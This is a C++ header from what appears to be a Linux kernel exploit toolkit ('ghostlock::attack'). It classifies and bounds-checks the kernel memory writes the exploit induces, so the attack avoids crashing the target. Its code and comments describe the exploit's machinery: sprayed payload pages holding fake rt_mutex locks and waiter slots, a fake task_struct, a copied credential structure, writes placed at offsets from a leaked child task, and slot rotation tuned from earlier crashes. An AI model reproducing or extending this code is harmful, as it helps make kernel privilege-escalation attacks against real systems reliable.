#ifndef GHOSTLOCK_ATTACK_WRITE_GUARD_HPP
#define GHOSTLOCK_ATTACK_WRITE_GUARD_HPP

/* pass5: classification + fail-closed range check for every kernel write
 * target we induce. Pure arithmetic over caller-supplied spans so the same
 * verdicts run on the device and in the host tests; the session gathers the
 * spans (ExploitSession::classify_write). */

#include <cstddef>
#include <cstdint>

/* Deliberately kernel-free (no kernel/constants.hpp, no kernel/target.h): this
 * header is reachable from exploit_session.hpp -> pipeline.hpp, whose host
 * tests compile without -DTARGET_CONFIG_H. The direct-map bounds are passed
 * in by the session (ExploitSession::classify_write), which already carries
 * the kernel includes. */

namespace ghostlock::attack {
    /* Intended-region proof for one target: [base, base+span) is a region we
 * can account for exactly — the leaked child task_struct for W2/W3/VR
 * (every target there is child_task + a compile-time/profile-known offset),
 * or empty (base=0, span=0) when no such region applies. A direct-map target
 * without a covering proof is rejected: that is the H-C net for targets
 * computed off the direct-map alias base, which aliases all physical RAM
 * including user pages. */
    struct WriteTargetProof final {
        std::uintptr_t base = 0;
        std::uintptr_t span = 0;
    };

    /* klass is a short key=value token: zero-page | sprayed | image | struct |
 * direct-map-alias | other. reason is the short abort token. */
    struct WriteTargetVerdict final {
        const char *klass;
        bool allowed;
        const char *reason;
    };

    /* pass6, crash #11: empty_zero_page is the source page for every userspace
 * zero-fill fault (.bss/.data). Any store we induce into it (the former
 * lockzero slots) poisons every freshly faulted zero page system-wide, so the
 * zero page is a HARD-REJECT class. Size = kernel::PAGE_SIZE; kept as a local
 * constant so this header stays kernel-free. */
    inline constexpr std::uintptr_t kZeroPageSpan = 0x1000;

    [[nodiscard]] inline bool write_proof_covers(const WriteTargetProof &proof,
                                                 std::uintptr_t va,
                                                 std::size_t len) noexcept {
        if (proof.span == 0 || len == 0 || va < proof.base) return false;
        const std::uintptr_t off = va - proof.base;
        return off < proof.span && len <= proof.span - off;
    }

    /* pass6, crash #11: the fake-lock backing and its waiter-enqueue slots live
 * on the sprayed payload page (class=sprayed, covered by the spray span), NOT
 * on empty_zero_page. Each armed walk consumes one fresh 0x40 slot; the walk
 * leaves the lock acquired and its dead stack node enqueued (spinlock+tree at
 * +0..+0x20), so slot reuse would make the next walk spin on a locked
 * spinlock — the budget/rotation in select_stack_route keeps that fail-closed.
 *
 * Base 0x2000 is the free zone shared by BOTH payload layouts (computed from
 * the stamped regions: select/compact stamps end at +0xD40 — fake_task runs to
 * pi_blocked_on +0x938 — and the TCP fallback layout stamps +0xe80 lock,
 * +0x1180 waiter, +0x5800 fake_task, +0x6800 cred copy; everything outside
 * [+0x2000, +0x2AD0) is clear in each). It also clears the mm-template residue
 * zone at the page base (crash #9). */
    inline constexpr std::uintptr_t kSprayLockAreaBase = 0x2000;
    inline constexpr std::uintptr_t kSprayLockSlotStride = 0x40;
    /* rt_mutex dirty extent per slot: wait_lock + waiters rb_root/leftmost +
 * owner. */
    inline constexpr std::uintptr_t kSprayLockSlotSpan = 0x20;
    inline constexpr std::uint32_t kSprayLockSlotRotation = 64;

    [[nodiscard]] inline std::uintptr_t spray_lock_slot(std::uintptr_t page_base,
                                                        std::uint32_t slot) noexcept {
        return page_base + kSprayLockAreaBase +
               kSprayLockSlotStride * (slot & (kSprayLockSlotRotation - 1u));
    }

    /* Hierarchy (first match wins): zero-va -> zero-page (pass6 hard-reject,
 * before any admit — a zero-page target must never be admitted as image or
 * sprayed) -> sprayed page -> detected image span (the pass4 span-guard
 * pattern) -> intended-region proof -> true direct map (unproven => reject) ->
 * everything else (reject). Image span admission inherits pass4's known limit:
 * the 256 MB span is wider than the real image, so it alone does not prove
 * non-user physical RAM; the sprayed and struct proofs are exact. zero_base is
 * the resolved empty_zero_page alias (0 = unknown/disabled: the check is then
 * inactive, zero-va still rejects VA 0). */
    [[nodiscard]] inline WriteTargetVerdict classify_write_target(
            std::uintptr_t va, std::size_t len,
            std::uintptr_t img_lo, std::uintptr_t img_hi,
            std::uintptr_t spray_lo, std::uintptr_t spray_hi,
            std::uintptr_t map_lo, std::uintptr_t map_hi,
            std::uintptr_t zero_base,
            const WriteTargetProof &proof) noexcept {
        if (va == 0 || len == 0) return {"other", false, "zero-va"};
        if (zero_base != 0) {
            /* Reject any overlap of [va, va+len) with [zero_base, zero_base+0x1000),
         * overflow-free: a target starting inside, or a span reaching in. */
            const bool starts_inside =
                    va >= zero_base && va - zero_base < kZeroPageSpan;
            const bool spans_into =
                    va < zero_base && len > zero_base - va;
            if (starts_inside || spans_into) {
                return {"zero-page", false, "zero-page-shared"};
            }
        }
        if (spray_hi > spray_lo && va >= spray_lo && va < spray_hi &&
            len <= spray_hi - va) {
            return {"sprayed", true, ""};
        }
        if (img_lo >= map_lo && img_hi > img_lo &&
            va >= img_lo && va < img_hi && len <= img_hi - va) {
            return {"image", true, ""};
        }
        if (write_proof_covers(proof, va, len)) return {"struct", true, ""};
        if (va > map_lo && va < map_hi) {
            return {"direct-map-alias", false, "unproven"};
        }
        return {"other", false, "out-of-range"};
    }
} // namespace ghostlock::attack

#endif // GHOSTLOCK_ATTACK_WRITE_GUARD_HPP
